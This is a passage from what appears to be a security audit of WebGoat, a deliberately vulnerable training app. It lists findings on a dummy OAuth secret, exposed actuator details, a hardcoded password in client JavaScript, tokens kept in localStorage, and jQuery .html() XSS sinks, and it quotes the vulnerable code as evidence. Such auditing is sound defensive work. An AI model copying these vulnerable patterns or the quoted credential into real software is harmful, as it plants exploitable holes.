- **Explanation**: The real secret is expected to come from `WEBGOAT_OAUTH_CLIENTSECRET`, but the file ships a literal `dummy` default. This is not a usable credential on its own, but it means a deployment that omits the override starts with a predictable, publicly known client secret rather than failing closed, and it is exposed via the `env`/`configprops` endpoints enabled on line 82.

### [LOW] Health endpoint details fully exposed

- **File**: `src/main/resources/application-webgoat.properties:81`
- **CWE**: CWE-200 (Exposure of Sensitive Information to an Unauthorized Actor)
- **Evidence**:
```
  81  management.endpoint.health.show-details=always
```
- **Explanation**: `show-details=always` makes the health endpoint return per-component health details (including the database component enabled on line 80) to any caller. Although these details are typically benign, combined with the unrestricted `env`/`configprops` exposure they reveal the internal service map, the configured database backend, and which components are live — cheap reconnaissance material and an unintended information leak for an application expected to be reachable only on loopback.

_No vulnerabilities found._

## src/main/resources/lessons/jwt/js/jwt-refresh.js

### [HIGH] Hardcoded password in client-side JavaScript
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:10`
- **CWE**: CWE-798
- **Evidence**:
```
        data: JSON.stringify({user: user, password: "bm5nhSkxCXZkKRy4"})
```
- **Explanation**: The credential is embedded directly in JavaScript shipped to the browser (and the page auto-invokes `login('Jerry')` on `document.ready` at line 2). Anyone who loads the page and views source (or intercepts the static file) recovers the password and the target username, and can reuse them to authenticate as `Jerry` — the client-side credential provides no real protection.

### [MEDIUM] Access and refresh tokens stored in `localStorage`
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:13`
- **CWE**: CWE-522
- **Evidence**:
```
            localStorage.setItem('access_token', response['access_token']);
            localStorage.setItem('refresh_token', response['refresh_token']);
```
- **Explanation**: Both tokens persist in `localStorage`, which is readable by any JavaScript executing in the page and survives across sessions. Any XSS (or any script injected via a third-party/compromised dependency) can read both tokens, replay the access token, and use the refresh token to mint further access tokens — defeating refresh-token rotation assumptions. The refresh token should not be kept in client-readable storage at all (e.g., HttpOnly cookie / server-side rotation), and the access token should not be exposed to arbitrary page scripts.

## src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js

### [HIGH] Unsanitized server-provided content rendered as raw HTML (XSS)

- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:173`
- **CWE**: CWE-79
- **Evidence**:
```javascript
  renderFeedback: function (feedback) {
      var s = this.removeSlashesFromJSON(feedback);
      this.$curFeedback.html(polyglot.t(s) || "");
      this.$curFeedback.show(400)
  },

  renderOutput: function (output) {
      var s = this.removeSlashesFromJSON(output);
      this.$curOutput.html(polyglot.t(s) || "");
      this.$curOutput.show(400)
  },
```
- **Explanation**: `feedback` and `output` come from the server response in `onSuccessResponse` and are passed through `removeSlashesFromJSON` (which actively un-escapes `\x` sequences) and `polyglot.t`, then injected via `.html()` with no sanitization. Because the server response for these lessons routinely echoes attacker/user-supplied input (e.g. an injected payload echoed back in feedback or reflected output), any HTML/JS in that response is rendered directly in the DOM and executed. The same sink appears at line 216 (`showTestParam`). This allows any attacker who can influence the server's feedback/output content to execute arbitrary script in the page context (session theft, actions as the user) — or, combined with a reflection in a lesson, to turn a server-reflecting flaw into persistent client-side script execution. Feedback/output should be inserted as text (`.text()`/`.html()` with an HTML sanitizer such as DOMPurify), and `removeSlashesFromJSON` should not be used to re-encode attacker-controlled content as markup.

### [LOW] Attribute-controlled function dispatch against a global registry

- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:86`
- **CWE**: CWE-94
- **Evidence**:
```javascript
                  var prepareDataFunctionName = $(curForm).attr('prepareData');
                  var callbackFunctionName = $(curForm).attr('callback');
                  var submitData = (typeof webgoat.customjs[prepareDataFunctionName] === 'function') ? webgoat.customjs[prepareDataFunctionName]() : $(curForm).serialize();
                  var additionalHeadersFunctionName = $(curForm).attr('additionalHeaders');
                  ...
                  var callbackFunction = (typeof webgoat.customjs[callbackFunctionName] === 'function') ? webgoat.customjs[callbackFunctionName] : function () {
                  };
```
- **Explanation**: The `prepareData`, `callback`, `additionalHeaders`, `successCallback`, `failureCallback`, and `informationalCallback` form attributes are used as keys into the global `webgoat.customjs` object, and the matched member is invoked with no validation beyond `typeof === 'function'`. Any attacker who can influence a form's attributes (e.g. via reflected lesson/feedback content or a DOM-injection flaw) can cause arbitrary registered client-side functions — e.g. ones that read/serialize data or issue requests with custom headers — to execute. The dispatch should be constrained to a fixed allowlist of known function names rather than arbitrary attribute-controlled keys.

### [LOW] Test helper renders attacker-influenced parameter as HTML

- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:216`
- **CWE**: CWE-79
- **Evidence**:
```javascript
              /* for testing */
              showTestParam: function (param) {
                  this.$el.find('.lesson-content').html('test:' + param);
              },
```
- **Explanation**: `param` is concatenated directly into `.html()`. If this helper is ever called with untrusted/user-influenced data outside of test tooling (or is reachable via dev tooling), it is an XSS sink of the same class as the `renderFeedback`/`renderOutput` sinks. It should be removed from production code or rendered as text.
